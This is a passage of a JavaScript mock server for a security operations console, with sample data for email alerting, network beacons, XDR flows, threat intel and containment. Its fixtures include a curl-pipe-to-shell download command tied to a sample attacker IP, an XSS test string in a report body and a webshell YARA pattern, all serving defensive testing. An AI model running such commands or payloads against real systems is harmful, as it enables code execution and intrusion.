      policy: { incident_min_severity: 'high', incident_risk_threshold: 100, alert_min_severity: 'critical', deception: true, deception_rules: ['edr-canary-touched', 'deception-*', '*honeytoken*', '*canary*', '*decoy*'], deception_tags: ['deception', 'canary', 'honeytoken'], ransomware: true, ransomware_rules: ['*ransomware*'], intel: true, intel_rules: ['ioc-*', 'dns-ioc-domain', 'ndr-tls-intel-match', '*intel-match*', 'intel-*'], intel_min_score: 80, endpoint: true, endpoint_rules: ['edr-agent-offline', '*tamper*'], containment: true, rule_overrides: { 'ssh-bruteforce': 'none' } },
      guards: { window_seconds: 60, critical_window_seconds: 10, update_minutes: 15, hourly_cap: 20, per_recipient_hourly: 30, rule_cooldown_minutes: 10, entity_cooldown_minutes: 10, storm_threshold: 20, storm_window_minutes: 5, storm_interval_minutes: 15, storm_end_below: 5, dedupe_minutes: 1440, summary_top_groups: 5, text_cap: 300 },
      quiet_hours: { enabled: false, start: '22:00', end: '07:00', utc_offset_minutes: 0 },
    },
    status: { enabled: true, delivery: true, pending: 0, sent_last_hour: 3, hourly_cap: 20, capped: 0, storm_since: null, storm_alerts: 0, log: { sent: 3, muted: 1, failed: 1 } },
    mutes: [mute], log, prefs: {},
  };
}

function notifyRoutes({ st, p, method, Q, body, send, admin, audit, me }) {
  const N = st.notify;
  const live = () => N.mutes.filter((x) => x.active && Date.parse(x.expires) > Date.now());
  const scopeText = (sc = {}) => {
    const parts = ['hosts', 'rules', 'tags', 'entities'].filter((k) => (sc[k] || []).length).map((k) => `${k} ${sc[k].join(', ')}`);
    return parts.length ? parts.join('; ') : 'all email alerting';
  };
  const tamper = (what) => N.log.unshift({ id: crypto.randomUUID(), created: iso(Date.now()), kind: 'tamper', subject: `[airgap-secops] HIGH Email alerting changed by ${me.username}: ${what}`, recipients: [...N.settings.critical_recipients, ...N.settings.recipients], status: 'queued', attempts: 0, error: null, sent: null, incident_id: null, items: 0, mute_id: null, note: 'tamper notice, never muted' });
  if (p === '/api/notify/mutes' && method === 'GET') return send(200, Q.all === '1' ? N.mutes : live());
  if (p === '/api/notify/me') {
    if (method === 'GET') return send(200, N.prefs[me.username] || { username: me.username, email: '', enabled: false, min_severity: 'high' });
    if (method === 'PUT') {
      if (!String(body.email || '').trim()) { delete N.prefs[me.username]; audit('notify.pref', me.username, 'removed'); return send(204); }
      if (!/^[^@\s]+@[^@\s]+$/.test(body.email)) return send(400, { error: `"${body.email}" is not an email address` });
      N.prefs[me.username] = { username: me.username, email: body.email.trim(), enabled: !!body.enabled, min_severity: body.min_severity || 'high' };
      audit('notify.pref', me.username, body.enabled ? 'email on' : 'email off');
      return send(200, N.prefs[me.username]);
    }
  }
  if (admin()) return;
  if (p === '/api/notify/settings') {
    if (method === 'GET') return send(200, { enabled: N.enabled, delivery: N.delivery, base_url: N.base_url, smtp: N.smtp, mute_default_minutes: N.mute_default_minutes, mute_max_minutes: N.mute_max_minutes, settings: N.settings, status: N.status });
    if (method === 'PUT') {
      const bad = [...(body.recipients || []), ...(body.critical_recipients || [])].find((a) => !/^[^@\s]+@[^@\s]+$/.test(a));
      if (bad !== undefined) return send(400, { error: `"${bad}" is not an email address` });
      N.settings = { ...N.settings, ...body };
      audit('notify.settings', 'notifications', `${N.settings.recipients.length} recipients`); tamper('settings saved');
      return send(200, N.settings);
    }
  }
  if (p === '/api/notify/test' && method === 'POST') {
    const id = crypto.randomUUID();
    N.log.unshift({ id, created: iso(Date.now()), kind: 'test', subject: '[airgap-secops] Test email', recipients: body.to ? [body.to] : N.settings.recipients, status: 'queued', attempts: 0, error: null, sent: null, incident_id: null, items: 0, mute_id: null, note: `test by ${me.username}` });
    audit('notify.test', id, body.to || 'default list');
    return send(200, { id, status: 'queued', delivery: N.delivery });
  }
  if (p === '/api/notify/log') return send(200, N.log.filter((e) => !Q.status || e.status === Q.status).slice(0, Number(Q.limit) || 200));
  let m;
  if ((m = /^\/api\/notify\/log\/([^/]+)$/.exec(p))) {
    const e = N.log.find((x) => x.id === m[1]);
    if (!e) return send(404, { error: 'No such mail.' });
    return send(200, { entry: e, text: `${e.subject}\n\nOpen the console: ${N.base_url}/`, html: `<!DOCTYPE html><html><body><p>${e.subject.replace(/</g, '&lt;')}</p></body></html>` });
  }
  if (p === '/api/notify/mutes' && method === 'POST') {
    if (!String(body.reason || '').trim()) return send(400, { error: 'a mute needs a reason' });
    const minutes = body.minutes ?? N.mute_default_minutes;
    if (minutes < 1 || minutes > N.mute_max_minutes) return send(400, { error: `a mute lasts 1 to ${N.mute_max_minutes} minutes` });
    const mine = N.prefs[me.username];
    if (body.send_to_me && !mine) return send(400, { error: 'set your own address under "Email me" first' });
    const x = { id: crypto.randomUUID(), created: iso(Date.now()), created_by: me.username, reason: body.reason.trim(), scope: { hosts: [], rules: [], tags: [], entities: [], ...(body.scope || {}) }, scope_text: scopeText(body.scope), expires: iso(Date.now() + minutes * 60000), ended: null, ended_by: null, send_to: body.send_to_me ? mine.email : null, summary: body.summary !== false, held: 0, active: true };
    N.mutes.unshift(x);
    audit('notify.mute.create', x.id, `${x.scope_text} (${x.reason})`); tamper('mute set');
    return send(201, x);
  }
  if ((m = /^\/api\/notify\/mutes\/([^/]+)$/.exec(p))) {
    const x = N.mutes.find((y) => y.id === m[1]);
    if (!x) return send(404, { error: 'No such mute.' });
    if (method === 'PATCH') {
      if (body.reason !== undefined) x.reason = body.reason;
      if (body.minutes) x.expires = iso(Date.now() + body.minutes * 60000);
      if (body.scope) { x.scope = { ...x.scope, ...body.scope }; x.scope_text = scopeText(x.scope); }
      audit('notify.mute.update', x.id, x.reason); tamper('mute changed');
      return send(200, x);
    }
    if (method === 'DELETE') {
      Object.assign(x, { active: false, ended: iso(Date.now()), ended_by: me.username });
      audit('notify.mute.end', x.id, `${x.held} mails held`); tamper('mute ended early');
      return send(200, x);
    }
  }
  return false;
}

// Sample network data: assets, conns, beacons, findings and two flows, all tied together by address.
function networkSample(now) {
  const MIN = 60000, HOUR = 3600000, DAY = 86400000;
  const t = (ms) => new Date(ms).toISOString().replace(/\.\d+Z$/, 'Z');
  const id = (n) => `0190a000-0000-7000-8000-${String(n).padStart(12, '0')}`;
  const C1 = '1:Q9ZBc/+4rXw2sL0mYhVn7aEo1Tg='; // holds '/', '+' and '=' like real community ids
  const C2 = '1:7x2kVf0pPq3uYb8Hc1nZ+Lw9Rm4=';
  const asset = (mac, ip, hostname, vendor, os, firstAgo, lastAgo, isNew, services, server_names, ja4, user_agents) => ({
    id: mac || `ip:${ip}`, mac: mac || '', ip, ips: [ip], hostname, vendor, os, first_seen: t(now - firstAgo), last_seen: t(now - lastAgo), new: isNew, services, server_names, ja4, user_agents,
  });
  const assets = [
    asset('00:11:32:aa:bc:01', '10.0.10.30', 'nas', 'Synology', 'Linux', 90 * DAY, 2 * MIN, false, ['tcp/445', 'tcp/5001', 'udp/5353'], ['updates.synology.example', 'pool.ntp.example'], ['t13d1516h2_8daaf6152771_b0da82dd1658'], ['Synology-DSM/7.2']),
    asset('b8:27:eb:44:55:66', '10.0.10.40', 'pi-sensor', 'Raspberry Pi', 'Linux', 5 * HOUR, 40000, true, ['tcp/22'], ['cdn.update-check.example', 'api.homeassistant.example'], ['t13d1812h2_a09f3c656075_e42f34c56612', 't12d1209h2_d34a8e72043a_b39be8c56bd8'], ['curl/8.5.0', 'Mozilla/5.0 (X11; Linux aarch64) Gecko/20100101 Firefox/121.0']),
    asset('', '10.0.20.9', 'esxi1', 'VMware', 'ESXi', 120 * DAY, 11 * MIN, false, ['tcp/443', 'tcp/902'], [], [], []),
    asset('a4:bb:6d:12:34:56', '10.0.10.20', 'desk1', 'Intel', 'Linux', 200 * DAY, 30000, false, ['tcp/22'], ['api.homeassistant.example', 'mirror.debian.example'], ['t13d1516h2_8daaf6152771_02713d6af862'], ['Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0']),
    asset('', '203.0.113.7', '', '', '', 20 * HOUR, 3 * HOUR, true, [], [], [], []),
  ];
  const conn = (n, ago, src, dst, sport, dport, transport, protocol, state, out, inn, cid) => ({
    id: id(7100 + n), time: t(now - ago), received: t(now - ago + 800), source: 'sensor', kind: 'ndr.conn', host: 'sensor1', severity: 'info', message: `${src} to ${dst}:${dport}`, src_ip: src, dst_ip: dst,
    fields: { 'network.community_id': cid, 'network.transport': transport, 'network.protocol': protocol, 'source.port': String(sport), 'destination.port': String(dport), 'conn.state': state, 'network.bytes_out': String(out), 'network.bytes_in': String(inn), 'network.packets_out': String(Math.ceil(out / 900)), 'network.packets_in': String(Math.ceil(inn / 900)), 'conn.duration_ms': '1800', 'conn.uid': `C${n}` },
    tags: [],
  });
  const conns = [
    conn(1, 4 * MIN, '10.0.10.40', '198.51.100.23', 51822, 443, 'tcp', 'tls', 'SF', 612, 1480, C1),
    conn(2, 5 * MIN, '10.0.10.40', '10.0.10.1', 40112, 53, 'udp', 'dns', 'SF', 80, 144, C2),
    conn(3, 9 * MIN, '10.0.10.40', '198.51.100.23', 51790, 443, 'tcp', 'tls', 'SF', 598, 1502, '1:bZk2Qm9sXw+0pD3aTn5LcVe8RyU='),
    conn(4, 12 * MIN, '10.0.10.20', '10.0.10.30', 49002, 445, 'tcp', 'smb', 'SF', 3.2e6, 9.8e7, '1:Tn5LcVe8RyUbZk2Qm9sXw+0pD3a='),
    conn(5, 20 * MIN, '203.0.113.7', '10.0.20.9', 60211, 443, 'tcp', '', 'S0', 60, 0, '1:Yh7cFJ1nQe4xTsa/Bq+9mZk3Wl0='),
  ];
  const beacon = (src, dst, port, proto, count, interval, icv, scv, size, score, alerted, explain, server_name = null, claimed_names = []) => ({ src, dst, port, proto, server_name, claimed_names, count, first_seen: t(now - DAY), last_seen: t(now - 4 * MIN), interval_s: interval, interval_cv: icv, size_mean: size, size_cv: scv, score, alerted, explain });
  const beacons = [
    beacon('10.0.10.40', '198.51.100.23', 443, 'tcp', 238, 60, 0.03, 0.05, 612, 94, true, '238 connections about every 60 s with 3% timing variation and near identical sizes look like a timer, not a person.', null, ['cdn.example']),
    beacon('10.0.10.30', '192.0.2.44', 123, 'udp', 96, 900, 0.08, 0.02, 76, 61, false, 'NTP polling every 15 min is regular but expected for a time client.'),
    beacon('10.0.20.9', '198.51.100.99', 443, 'tcp', 41, 3600, 0.21, 0.4, 2310, 38, false, 'Hourly connections with some size variation; probably update checks.', 'updates.example'),
  ];
  const alert = (n, ago, rule, title, severity, ents, summary) => ({ id: id(7000 + n), time: t(now - ago), rule_id: rule, title, severity, risk: 30, techniques: [], entities: ents.map(([kind, value]) => ({ kind, value })), event_ids: [], summary, incident_id: null, status: 'open' });
  const alerts = [
    alert(1, 6 * MIN, 'ndr.beacon', 'Beaconing to 198.51.100.23', 'high', [['ip', '10.0.10.40'], ['ip', '198.51.100.23']], '10.0.10.40 connected to 198.51.100.23:443 238 times about every 60 s.'),
    alert(2, 40 * MIN, 'ndr-new-device', 'New device on the network', 'low', [['ip', '10.0.10.40']], 'A Raspberry Pi appeared at 10.0.10.40.'),
    alert(3, 3 * HOUR, 'ndr.dns-tunnel', 'Possible DNS tunneling to tunnel.example', 'medium', [['ip', '10.0.10.40']], 'High entropy labels under tunnel.example, 410 queries in an hour.'),
  ];
  const rec = (n, ago, kind, src, dst, sport, dport, transport, cid, fields) => ({
    id: id(7200 + n), time: t(now - ago), source: 'sensor', kind, host: 'sensor1', severity: 'info', message: kind, src_ip: src, dst_ip: dst,
    fields: { 'network.community_id': cid, 'network.transport': transport, 'source.port': String(sport), 'destination.port': String(dport), ...fields }, tags: [],
  });
  const flows = {
    [C1]: {
      conns: [conns[0]],
      records: [rec(1, 4 * MIN, 'ndr.tls', '10.0.10.40', '198.51.100.23', 51822, 443, 'tcp', C1, { 'tls.version': 'TLSv1.3', 'tls.client.server_name': 'cdn.update-check.example', 'tls.client.ja4': 't13d1812h2_a09f3c656075_e42f34c56612' })],
      endpoint: [{ ...rec(2, 4 * MIN, 'edr.network', '10.0.10.40', '198.51.100.23', 51822, 443, 'tcp', C1, { 'network.direction': 'outbound', 'process.executable': '/usr/bin/curl', 'process.entity_id': '5f0c9d2a41b7e8c3' }), source: 'agent', host: 'pi-sensor', action: 'connection_open' }],
      alert_ids: [id(7001)],
      pcap: { available: true, agent_id: '0190b000-0000-7000-8000-000000000002', hostname: 'nas' },
    },
    [C2]: {
      conns: [conns[1]],
      records: [
        rec(3, 5 * MIN, 'ndr.dns', '10.0.10.40', '10.0.10.1', 40112, 53, 'udp', C2, { 'dns.question.name': 'cdn.update-check.example', 'dns.question.type': 'A', 'dns.response_code': 'NOERROR', 'dns.answers': '198.51.100.23' }),
        rec(4, 5 * MIN, 'ndr.http', '10.0.10.40', '10.0.10.1', 40112, 80, 'tcp', C2, { 'http.request.method': 'GET', 'url.domain': 'cdn.update-check.example', 'url.path': '/v1/check', 'http.response.status_code': '200', 'user_agent.original': 'curl/8.5.0' }),
        rec(5, 5 * MIN, 'ndr.ssh', '10.0.10.40', '10.0.10.1', 40112, 22, 'tcp', C2, { 'ssh.client': 'SSH-2.0-OpenSSH_9.6', 'ssh.server': 'SSH-2.0-dropbear_2022.83' }),
        rec(6, 5 * MIN, 'ndr.dhcp', '10.0.10.40', '10.0.10.1', 68, 67, 'udp', C2, { 'dhcp.hostname': 'pi-sensor', 'source.mac': 'b8:27:eb:44:55:66', 'dhcp.assigned_ip': '10.0.10.40' }),
      ],
      endpoint: [],
      alert_ids: [],
      pcap: { available: false, reason: 'no agent sensor module saw this flow; a standalone airgap-sensor keeps its packets in its own ring (airgap-sensor extract on that host)' },
    },
  };
  return { assets, conns, beacons, alerts, flows };
}

// ---- XDR glue routes (docs/API.md, "XDR") ----

// A minimal classic pcap: the global header and one empty Ethernet frame.
const PCAP_BYTES = Buffer.from([0xd4, 0xc3, 0xb2, 0xa1, 2, 0, 4, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0xff, 0xff, 0, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 14, 0, 0, 0, 14, 0, 0, 0, 2, 0, 0, 0, 0, 0xb, 2, 0, 0, 0, 0, 0xa, 8, 0]);

function xdrRoutes({ st, p, method, Q, send, res, analyst, audit }) {
  const net = (st.net ||= networkSample(st.now));
  const pending = (c) => send(202, { command_id: c.id, state: c.state, agent_id: c.agent_id, hostname: (st.agents.find((a) => a.id === c.agent_id) || {}).hostname || '', poll: '/api/network/pcap?command=' + c.id });
  if (p === '/api/network/pcap' && method === 'GET') {
    if (analyst()) return;
    if (Q.command) {
      const c = st.commands.find((x) => x.id === Q.command);
      if (!c || c.action !== 'pcap') return send(c ? 400 : 404, { error: c ? 'That command is not a pcap download.' : 'No such command.' });
      if (c.state === 'done' && c.file) {
        audit('network.pcap_download', c.args.community_id, `${PCAP_BYTES.length} bytes`);
        res.writeHead(200, { 'Content-Type': 'application/vnd.tcpdump.pcap', 'Content-Disposition': `attachment; filename="flow-${c.id}.pcap"` });
        return res.end(PCAP_BYTES);
      }
      if (c.state === 'queued' || c.state === 'sent') return pending(c);
      return send(409, { error: `the pcap command is ${c.state} without a file` });
    }
    if (!Q.id) return send(400, { error: 'id (a Community ID) or command is required' });
    const f = net.flows[Q.id];
    if (!f || !f.pcap.available) return send(404, { error: 'no agent sensor module saw this flow in that time' });
    let c = st.commands.find((x) => x.action === 'pcap' && x.args.community_id === Q.id && ['queued', 'sent', 'done'].includes(x.state));
    if (!c) {
      const at = new Date(f.conns[0].time).getTime();
      c = { id: uuid(st.nextId++), agent_id: f.pcap.agent_id, action: 'pcap', args: { community_id: Q.id, from: iso(at - 60000), to: iso(at + 60000) }, state: 'queued', author: 'mock', incident_id: null, created: iso(Date.now()), sent: null, finished: null, output: null, file: null };
      st.commands.unshift(c);
      audit('fleet.pcap', f.pcap.hostname, JSON.stringify(c.args));
    }
    return pending(c);
  }
  // The mock's sensor agent answers a pcap command over two polls: sent, then done with a file.
  let m;
  if (method === 'GET' && (m = /^\/api\/fleet\/commands\/([^/]+)$/.exec(p))) {
    const c = st.commands.find((x) => x.id === m[1] && x.action === 'pcap');
    if (!c) return false;
    if (c.state === 'queued') Object.assign(c, { state: 'sent', sent: iso(Date.now()) });
    else if (c.state === 'sent') Object.assign(c, { state: 'done', finished: iso(Date.now()), output: { packets: 1, bytes: PCAP_BYTES.length }, file: { sha256: 'c'.repeat(64), size: PCAP_BYTES.length } });
    return send(200, c);
  }
  if ((m = /^\/api\/fleet\/agents\/([^/]+)\/vulns$/.exec(p)) && method === 'GET') {
    const ag = st.agents.find((x) => x.id === m[1]);
    if (!ag) return send(404, { error: 'No such agent.' });
    if (ag.hostname !== 'web1') return send(200, { agent_id: ag.id, os: ag.os, os_family: ag.os.startsWith('Debian') ? 'debian:trixie' : null, checked: null, packages: 0, kev: 0, hits: [] });
    return send(200, {
      agent_id: ag.id, os: ag.os, os_family: 'debian:trixie', checked: iso(st.now - 3600000), packages: 1214, kev: 1, hits: [
        { package: 'xz-utils', installed: '5.6.0-0.2', fixed: '5.6.1+really5.4.5-1', cves: ['CVE-2024-3094'], severity: 'critical', kev: true, kev_due: '2024-04-19', advisory: 'DSA-5649-1' },
        { package: 'openssl', installed: '3.3.1-1', fixed: '3.3.2-1', cves: ['CVE-2024-0001'], severity: 'high', kev: false, kev_due: null, advisory: 'DSA-5764-1' },
        { package: 'vim', installed: '2:9.1.0016-1', fixed: null, cves: ['CVE-2024-22667'], severity: 'low', kev: false, kev_due: null, advisory: 'CVE-2024-22667' },
      ],
    });
  }
  if ((m = /^\/api\/incidents\/([^/]+)\/xdr$/.exec(p)) && method === 'GET') {
    if (!st.incidents.some((i) => i.id === m[1])) return send(404, { error: 'No such incident.' });
    const cid = Object.keys(net.flows)[0];
    const c = net.flows[cid].conns[0];
    const fld = (k) => (c.fields || {})[k] || null;
    return send(200, {
      keys: [{ kind: 'community_id', value: cid }, { kind: 'storyline', value: 'p-bash' }],
      flows: [{ community_id: cid, time: c.time, kind: c.kind, sensor: c.host, src_ip: c.src_ip, src_port: fld('source.port'), dst_ip: c.dst_ip, dst_port: fld('destination.port'), transport: fld('network.transport'), protocol: fld('network.protocol'), bytes_out: fld('network.bytes_out'), bytes_in: fld('network.bytes_in') }],
      storylines: [{ root: 'p-bash', host: 'web1', name: 'bash', command_line: 'bash -c curl -s http://203.0.113.7/payload.sh | sh' }],
      truncated: false,
    });
  }
  return false;
}

// ---- threat intel sample data and routes (docs/API.md, "Threat intel") ----

function intelState(now, iocs, events, rules, attack) {
  const MIN = 60000, HOUR = 3600000, DAY = 86400000;
  const sid = (t, n) => `${t}--0190a000-0000-7000-8000-${String(n).padStart(12, '0')}`;
  const ID = { actor: sid('intrusion-set', 1), rat: sid('malware', 2), t1110: sid('attack-pattern', 3), t1059: sid('attack-pattern', 4), t1021: sid('attack-pattern', 5), t1071: sid('attack-pattern', 6), report: sid('report', 7) };
  const obj = (id, type, name, ext, aliases, description, source = 'mitre-attack') => ({ id, type, name, external_id: ext, aliases, description, revoked: false, source, modified: iso(now - 30 * DAY) });
  const objects = [
    obj(ID.actor, 'intrusion-set', 'Example Bear', 'G9001', ['APT-Example', 'Cozy Example'], 'A sample intrusion set that brute forces SSH on internet-facing servers and then drops a remote access tool.'),
    obj(ID.rat, 'malware', 'ExampleRAT', 'S9001', ['ERAT'], 'A sample remote access tool that talks to its operator over HTTPS.'),
    obj(ID.t1110, 'attack-pattern', 'Brute Force', 'T1110', [], 'Adversaries guess passwords.'),
    obj(ID.t1059, 'attack-pattern', 'Command and Scripting Interpreter', 'T1059', [], 'Adversaries run commands through an interpreter.'),
    obj(ID.t1021, 'attack-pattern', 'Remote Services', 'T1021', [], 'Adversaries log in to remote services.'),
    obj(ID.t1071, 'attack-pattern', 'Application Layer Protocol', 'T1071', [], 'Adversaries blend in with normal traffic.'),
    obj(ID.report, 'report', 'Example Bear SSH campaign', '', [], 'Campaign write-up.', 'manual'),
  ];
  const edges = [
    { from: ID.actor, to: ID.rat, rel: 'uses' }, { from: ID.actor, to: ID.t1110, rel: 'uses' }, { from: ID.actor, to: ID.t1021, rel: 'uses' },
    { from: ID.rat, to: ID.t1059, rel: 'uses' }, { from: ID.rat, to: ID.t1071, rel: 'uses' }, { from: ID.rat, to: ID.t1110, rel: 'uses' },
    { from: 'ip:203.0.113.7', to: ID.rat, rel: 'indicates' }, { from: 'domain:evil.example', to: ID.actor, rel: 'indicates' },
    { from: ID.report, to: ID.actor, rel: 'object-ref' }, { from: ID.report, to: 'ip:203.0.113.7', rel: 'object-ref' },
  ];
  const ev = (rule, points, detail) => ({ rule, points, detail });
  const src = (source, reliability, confidence, first, last, count) => ({ source, reliability, confidence, first_seen: iso(now - first), last_seen: iso(now - last), count });
  const extra = {
    ioc1: { evidence: [ev('source-reliability', 40, 'abuse.ch is rated B'), ev('source-confidence', 8, 'reported with confidence 90'), ev('corroboration', 8, '1 further source: otx'), ev('recently-seen', 5, 'seen 2 hours ago')], sources: [src('abuse.ch', 'B', 90, 20 * DAY, 2 * HOUR, 14), src('otx', 'C', 70, 6 * DAY, 1 * DAY, 3)] },
    ioc2: { evidence: [ev('source-reliability', 40, 'manual entries are rated B')], sources: [src('manual', 'B', 60, 9 * DAY, 9 * HOUR, 1)] },
    ioc3: { evidence: [ev('source-reliability', 30, 'otx is rated C'), ev('source-confidence', 5, 'reported with confidence 75'), ev('decay', -7, 'no new observation for 3 days; half-life 90 days')], sources: [src('otx', 'C', 75, 3 * DAY, 3 * DAY, 1)] },
    ioc4: { evidence: [ev('source-reliability', 30, 'misp is rated C'), ev('decay', -15, 'no new observation for 12 days; half-life 730 days')], sources: [src('misp', 'C', 50, 12 * DAY, 12 * DAY, 1)] },
    ioc5: { evidence: [ev('source-reliability', 40, 'abuse.ch is rated B'), ev('source-confidence', 7, 'reported with confidence 85'), ev('recently-seen', 5, 'seen 1 day ago')], sources: [src('abuse.ch', 'B', 85, 1 * DAY, 1 * DAY, 1)] },
    ioc6: { evidence: [ev('source-reliability', 30, 'otx is rated C')], sources: [src('otx', 'C', 40, 2 * DAY, 2 * DAY, 1)], warninglist: { list: 'Public DNS resolvers', entry: '8.8.8.8' } },
  };
  iocs.push({ id: 'ioc6', type: 'ip', value: '8.8.8.8', source: 'otx', confidence: 40, severity: 'low', tags: ['resolver'], description: 'Seen in a scan report', first_seen: iso(now - 2 * DAY), last_seen: iso(now - 2 * DAY), expires: null, hits: 0 });
  const sg = (id, ioc, hunt, value, ev0, host, field, ago, verdict = '') => ({ id, ioc_id: ioc, hunt_id: hunt, value, event_id: ev0, host, time: iso(now - ago), field, matched: value, verdict, note: '', marked_by: verdict ? 'alice' : '', marked_at: verdict ? iso(now - ago + 5 * MIN) : null });
  const sightings = [
    sg('sg1', 'ioc1', '', '203.0.113.7', uuid(1000), 'web1', 'src_ip', 2 * HOUR, 'true_positive'),
    sg('sg2', 'ioc1', '', '203.0.113.7', uuid(1007), 'web1', 'src_ip', 3 * HOUR),
    sg('sg3', 'ioc1', '', '203.0.113.7', uuid(1014), 'web1', 'src_ip', 5 * HOUR),
    sg('sg4', 'ioc2', '', '198.51.100.23', uuid(1002), 'gw', 'src_ip', 9 * HOUR),
    sg('sg5', '', 'hunt1', 'webshell_generic', uuid(1020), 'web1', 'yara.rule', 4 * HOUR),
  ];
  const feed = (f) => ({ title: f.name, url: `https://feed.example/${f.name}`, format: 'csv', schedule_secs: 86400, min_interval_secs: 300, enabled: false, reliability: 'C', licence: '', api_key_file: '', key_set: false, auth: 'none', tags: [], severity: 'medium', max_bytes: 5000000, builtin: false, last_run: null, last_status: '', last_error: '', last_ok: null, next_run: null, last_counts: { added: 0, updated: 0, skipped: 0, objects: 0, vulns: 0 }, indicators: 0, ...f });
  const feeds = [
    feed({ name: 'urlhaus', title: 'abuse.ch URLhaus', parser: 'urlhaus-csv', schedule_secs: 3600, enabled: true, reliability: 'B', builtin: true, licence: 'CC0 1.0; abuse.ch asks that you do not hammer the endpoint', last_run: iso(now - 20 * MIN), last_status: 'ok', last_ok: iso(now - 20 * MIN), next_run: iso(now + 40 * MIN), last_counts: { added: 12, updated: 3, skipped: 1, objects: 0, vulns: 0 }, indicators: 412 }),
    feed({ name: 'mitre-attack', title: 'MITRE ATT&CK enterprise', parser: 'stix', schedule_secs: 604800, enabled: true, reliability: 'A', builtin: true, licence: 'MITRE ATT&CK terms of use', last_run: iso(now - 2 * HOUR), last_status: 'error', last_error: 'GET https://feed.example/enterprise-attack.json: connection refused', next_run: iso(now + 6 * DAY) }),
    feed({ name: 'cisa-kev', title: 'CISA Known Exploited Vulnerabilities', parser: 'cisa-kev', schedule_secs: 86400, enabled: false, reliability: 'A', builtin: true, licence: 'US government work, public domain' }),
  ];
  const mkHunt = (h) => ({ description: '', source: '', query: '', conditions: [], severity: 'medium', enabled: true, rule_names: [], author: 'alice', created: iso(now - 5 * DAY), updated: iso(now - 1 * DAY), matches: 0, last_match: null, ...h });
  const hunts = [
    mkHunt({ id: 'hunt1', name: 'Webshell strings', kind: 'yara', description: 'Common PHP webshell markers', severity: 'high', source: 'rule webshell_generic\n{\n    strings:\n        $a = "eval(base64_decode("\n    condition:\n        $a\n}\n', rule_names: ['webshell_generic'], matches: 1, last_match: iso(now - 4 * HOUR) }),
    mkHunt({ id: 'hunt2', name: 'Scanner range logins', kind: 'pattern', description: 'Logins from the documentation range', enabled: false, conditions: [{ field: 'src_ip', op: 'cidr', value: '203.0.113.0/24' }, { field: 'action', op: 'eq', value: 'login_failure' }], matches: 5, last_match: iso(now - 25 * MIN) }),
  ];
  const reports = [{
    id: ID.report, title: 'Example Bear SSH campaign', tlp: 'amber', published: iso(now - 4 * DAY), created: iso(now - 4 * DAY), modified: iso(now - 1 * DAY), author: 'alice', source: 'manual',
    body: '# Summary\n\nExample Bear brute forces **SSH** on exposed servers, then installs `ExampleRAT`.\n\n## Indicators\n\n- 203.0.113.7 scans and logs in\n- evil.example hosts the second stage\n\n## Notes\n\n1. Check `sshd` logs for the source address\n2. Beware of payloads such as <img src=x onerror=alert(1)> in log fields\n\n```\nfailed password for root from 203.0.113.7\n```\n',
    indicators: [{ type: 'ip', value: '203.0.113.7', ioc_id: 'ioc1' }, { type: 'domain', value: 'evil.example', ioc_id: 'ioc3' }], objects: [{ id: ID.actor, type: 'intrusion-set', label: 'Example Bear', external_id: 'G9001' }], techniques: [{ id: 'T1110', name: 'Brute Force' }],
  }];
  const wl = (id, name, description, type, builtin, values) => ({ id, name, description, type, version: 20261201, enabled: true, builtin, entries: values.length, values });
  const warninglists = [
    wl('wl1', 'Public DNS resolvers', 'Well-known recursive resolvers', 'cidr', true, ['8.8.8.8/32', '8.8.4.4/32', '1.1.1.1/32', '9.9.9.9/32']),
    wl('wl2', 'Corporate scanners', 'Vulnerability scanners we run ourselves', 'cidr', false, ['10.0.20.0/24', '10.0.10.20/32']),
  ];
  const kev = [
    { cve: 'CVE-2025-32463', vendor: 'Sudo', product: 'sudo', name: 'Sudo chroot privilege escalation', date_added: '2025-09-29', due_date: '2025-10-20', ransomware: 'Unknown', description: 'Sudo allows local privilege escalation through the chroot option.' },
    { cve: 'CVE-2024-3094', vendor: 'Tukaani', product: 'xz', name: 'XZ Utils backdoor', date_added: '2024-04-01', due_date: '2024-04-22', ransomware: 'Unknown', description: 'Malicious code in the xz release tarballs.' },
    { cve: 'CVE-2023-4863', vendor: 'Google', product: 'Chromium WebP', name: 'WebP heap overflow', date_added: '2023-09-13', due_date: '2023-10-04', ransomware: 'Known', description: 'A heap buffer overflow in libwebp.' },
  ];
  const vulns = [
    { package: 'openssl', installed: '3.0.13-1', fixed: '3.0.15-1', cves: ['CVE-2024-5535'], severity: 'medium', kev: false, kev_due: '', advisory: 'ASA-202406-1' },
    { package: 'sudo', installed: '1.9.15p5-1', fixed: '1.9.17-1', cves: ['CVE-2025-32463'], severity: 'high', kev: true, kev_due: '2025-10-20', advisory: 'ASA-202507-1' },
  ];
  const taxii = { clients: [{ id: 'tc1', name: 'misp-prod', created: iso(now - 20 * DAY), last_used: iso(now - 3 * HOUR), enabled: true }], collections: [{ id: 'indicators', title: 'Indicators', objects: 412 }, { id: 'graph', title: 'Knowledge graph', objects: 87 }] };
  const parsers = ['list', 'csv', 'stix', 'urlhaus-csv', 'threatfox-json', 'cisa-kev', 'taxii'].map((name) => ({ name, format: name.includes('json') ? 'json' : 'text', description: `The ${name} parser` }));
  return { ID, objects, edges, extra, sightings, feeds, feedsEnabled: true, attackLoaded: true, hunts, reports, warninglists, kev, vulns, taxii, parsers };
}

// Network containment through UniFi (docs/API.md "Network containment (UniFi)").
function containSample(now) {
  const MIN = 60000, HOUR = 3600000;
  const t = (ms) => new Date(ms).toISOString().replace(/\.\d+Z$/, 'Z');
  const cid = (n) => `0190c000-0000-7000-8000-${String(n).padStart(12, '0')}`;
  const ap = { kind: 'ap', mac: '74:ac:b9:00:00:03', name: 'U6 Pro - Office', port: null, ssid: 'Home' };
  const sw = (port) => ({ kind: 'switch', mac: '74:ac:b9:00:00:02', name: 'Rack switch', port, ssid: null });
  const client = (mac, ip, hostname, name, oui, network, uplink, online, extra = {}) => ({ mac, ip, hostname, name, oui, network, network_id: network === 'LAN' ? 'net-lan' : 'net-iot', wired: !!uplink && uplink.kind === 'switch', uplink, last_seen: Math.round((now - (online ? MIN : 3 * HOUR)) / 1000), online, blocked: false, fixed_ip: null, ...extra });
  const clients = [
    client('b8:27:eb:44:55:66', '10.0.10.40', 'pi-sensor', null, 'Raspberry Pi', 'LAN', ap, true),
    client('00:11:32:aa:bc:01', '10.0.10.30', 'nas', 'NAS', 'Synology', 'LAN', sw(4), true, { fixed_ip: '10.0.10.30' }),
